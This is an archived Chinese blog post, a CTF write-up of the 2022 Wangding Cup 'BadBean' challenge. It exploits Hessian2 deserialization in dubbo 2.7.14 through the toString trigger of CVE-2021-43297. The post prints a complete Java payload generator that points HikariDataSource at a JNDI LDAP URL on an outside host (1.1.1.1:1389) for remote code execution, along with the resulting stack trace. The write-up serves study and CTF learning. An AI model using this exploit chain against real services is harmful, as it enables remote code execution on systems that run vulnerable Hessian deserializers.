---
title: 网鼎杯2022 BadBean Hessian2反序列化 | Y4er
author: Y4er
blog_name: Y4er's Blog
blog_url: https://y4er.com/
source_url: https://y4er.com/posts/wangdingbei-badbean-hessian2
published_at: '2022-08-27'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- CTF
- Java
- Hessian
summary: 所以要找一个触发tostring的，给的版本是dubbo-2.7.14.jar，这个版本有一个任意tostring调用CVE-2021-43297 见。
license: 版权归原作者所有
content_hash: sha256:355e8889b46c31a75072eaeb6d96af676d4d52680e68fe78d877e6e2854f70c1
---

> **原文标题**：网鼎杯2022 BadBean Hessian2反序列化 | Y4er
> **作者 / 博客**：Y4er（[Y4er's Blog](https://y4er.com/)）
> **原文链接**：<https://y4er.com/posts/wangdingbei-badbean-hessian2>
> **发布日期**：2022-08-27 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[← 全部文章](/posts/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)

# 网鼎杯2022 BadBean Hessian2反序列化

所以要找一个触发tostring的，给的版本是dubbo-2.7.14.jar，这个版本有一个任意tostring调用CVE-2021-43297 见。

Y4er2022年8月27日3 分钟阅读

[#CTF](/tags/CTF/)[#Java](/tags/Java/)[#Hessian](/tags/Hessian/)

`com.ctf.badbean.bean.MyBean#toString`可以触发getter

![image.png](./images/01.webp)

所以要找一个触发tostring的，给的版本是dubbo-2.7.14.jar，这个版本有一个任意tostring调用CVE-2021-43297 见<https://paper.seebug.org/1814/>

原理是在`com.alibaba.com.caucho.hessian.io.Hessian2Input#expect`有一处tostring调用

![image.png](./images/02.webp)

对象和string拼接触发tostring，那么可以用这个来触发mybean的tostring。

在`com.alibaba.com.caucho.hessian.io.Hessian2Input#readString()`中

```java
public String readString() throws IOException {
    int tag = this.read();
    int ch;
    switch(tag) {
    case 0:
    case 1:
    case 2:
    case 3:
...
    case 31:
        this._isLastChunk = true;
        this._chunkLength = tag - 0;
        this._sbuf.setLength(0);

        while((ch = this.parseChar()) >= 0) {
            this._sbuf.append((char)ch);
        }

        return this._sbuf.toString();
    case 32:
    case 33:
    ...
    case 67:
    ...
    case 127:
    default:
        throw this.expect("string", tag);
    case 48:
    case 49:
    case 50:
    ...
    case 253:
    case 254:
    case 255:
        return String.valueOf((tag - 248 << 8) + this.read());
    }
}
```

如果读到的tag不满足case，那么调用`this.expect("string", tag);`

![image.png](./images/03.webp)

在上图中，左边case2之后走了default，而右边case6没有走default，也就是说，我们只需要让tag走到default上没有条件的case即可。这里先取67，而不取别的值呢？

在`com.alibaba.com.caucho.hessian.io.Hessian2Input#readObject(java.util.List<java.lang.Class<?>>)`先拿到tag为67，进入case

```java
case 67:
    this.readObjectDefinition((Class)null);
    return this.readObject();
```

readObjectDefinition调用readString

![image.png](./images/04.webp)

此时tag仍为67

![image.png](./images/05.webp)

而67会进入default `throw this.expect("string", tag);`中触发tostring。

也就是说，67满足了两个条件

1. 在`Hessian2Input#readObject`中可以走到readString
2. 在readString可以进入`this.expect("string", tag)`

所以这个67的值取得很巧妙。

接下来我们需要重写writeString函数对应readString，自定义序列化流程来赋予67属性。

![image.png](./images/06.webp)

然后写payload

```java
package com.ctf.badbean.main;

import com.alibaba.com.caucho.hessian.io.Hessian2Input;
import com.alibaba.com.caucho.hessian.io.Hessian2Output;
import com.zaxxer.hikari.HikariDataSource;

import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.util.Base64;

public class Main {
    public static void main(String[] args) throws Exception {
        ByteArrayOutputStream byteArrayOutputStream = new ByteArrayOutputStream();
        HikariDataSource ds = new HikariDataSource();
        ds.setPoolName("pool");
        ds.setDataSourceJNDI("ldap://1.1.1.1:1389/TomcatBypass/TomcatEcho/1");
        Hessian2Output out = new Hessian2Output(byteArrayOutputStream);
        Object o = new com.ctf.badbean.bean.MyBean("", "", ds, com.zaxxer.hikari.HikariDataSource.class);
        out.writeString("aaa");
        out.writeObject(o);
        out.flushBuffer();
        System.out.println(Base64.getEncoder().encodeToString(byteArrayOutputStream.toByteArray()));
        Hessian2Input hessian2Input = new Hessian2Input(new ByteArrayInputStream((byteArrayOutputStream.toByteArray())));
        hessian2Input.readObject();
    }
}
```

通过writeString写一个aaa进去来赋予67属性。然后用mybean的tostring触发HikariDataSource的getConnection触发jndi注入，完整堆栈如下。

```
lookup:417, InitialContext (javax.naming)
initializeDataSource:328, PoolBase (com.zaxxer.hikari.pool)
<init>:114, PoolBase (com.zaxxer.hikari.pool)
<init>:105, HikariPool (com.zaxxer.hikari.pool)
getConnection:97, HikariDataSource (com.zaxxer.hikari)
invoke0:-1, NativeMethodAccessorImpl (sun.reflect)
invoke:62, NativeMethodAccessorImpl (sun.reflect)
invoke:43, DelegatingMethodAccessorImpl (sun.reflect)
invoke:498, Method (java.lang.reflect)
toString:34, MyBean (com.ctf.badbean.bean)
valueOf:2994, String (java.lang)
append:137, StringBuilder (java.lang)
expect:3566, Hessian2Input (com.alibaba.com.caucho.hessian.io)
readString:1883, Hessian2Input (com.alibaba.com.caucho.hessian.io)
readObjectDefinition:2824, Hessian2Input (com.alibaba.com.caucho.hessian.io)
readObject:2745, Hessian2Input (com.alibaba.com.caucho.hessian.io)
readObject:2308, Hessian2Input (com.alibaba.com.caucho.hessian.io)
main:27, Main (com.ctf.badbean.main)
```

另外序列化时会报HikariDataSource没有实现Serializable接口的错误，直接重写`com.alibaba.com.caucho.hessian.io.SerializerFactory#getDefaultSerializer`加上一行

![image.png](./images/07.webp)

本机校验罢了，神奇，over。

文笔垃圾，措辞轻浮，内容浅显，操作生疏。不足之处欢迎大师傅们指点和纠正，感激不尽。

[← 上一篇**CVE-2022-36923 ManageEngine OpManager getUserAPIKey Authentication Bypass**](/posts/cve-2022-36923-manageengine-opmanager-getuserapikey-authentication-bypass/)

[下一篇 →**Tomcat Upgrade Memshell**](/posts/tomcat-upgrade-memshell/)

Continue reading

## 相关文章

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2023年6月8日4 分钟阅读

## [VMware VRealize Network Insight 命令注入和目录穿越及补丁绕过](/posts/vmware-vrealize-network-insight-command-inject-and-directory-traversal/)

本文分为两部分，前半部分主要是对VMSA-2022-0031的分析，后半部分是我挖的补丁绕过，官方公告是VMSA-2023-0012。

[#vRNI](/tags/vRNI/)[#Java](/tags/Java/)[#RCE](/tags/RCE/)

[→](/posts/vmware-vrealize-network-insight-command-inject-and-directory-traversal/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2023年6月8日4 分钟阅读

## [Nacos Hessian 反序列化 RCE](/posts/nacos-hessian-rce/)

漏洞概述 由于7848端口采用hessian协议传输数据，反序列化未设置白名单导致存在RCE漏洞。

[#nacos](/tags/nacos/)[#Java](/tags/Java/)[#RCE](/tags/RCE/)

[→](/posts/nacos-hessian-rce/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2023年4月12日3 分钟阅读

## [VMware vROPS RCE of java bean](/posts/vmware-vrops-rce-of-java-bean/)

前言 这个漏洞是看了mrme的文章之后 顺手看了看vROPS，发现也存在这个漏洞，于是有此文，漏洞比较简单，下面简单写一下。这是一个授权后的RCE漏洞。

[#Java](/tags/Java/)[#bean](/tags/bean/)[#RCE](/tags/RCE/)[#vROPS](/tags/vROPS/)

[→](/posts/vmware-vrops-rce-of-java-bean/)
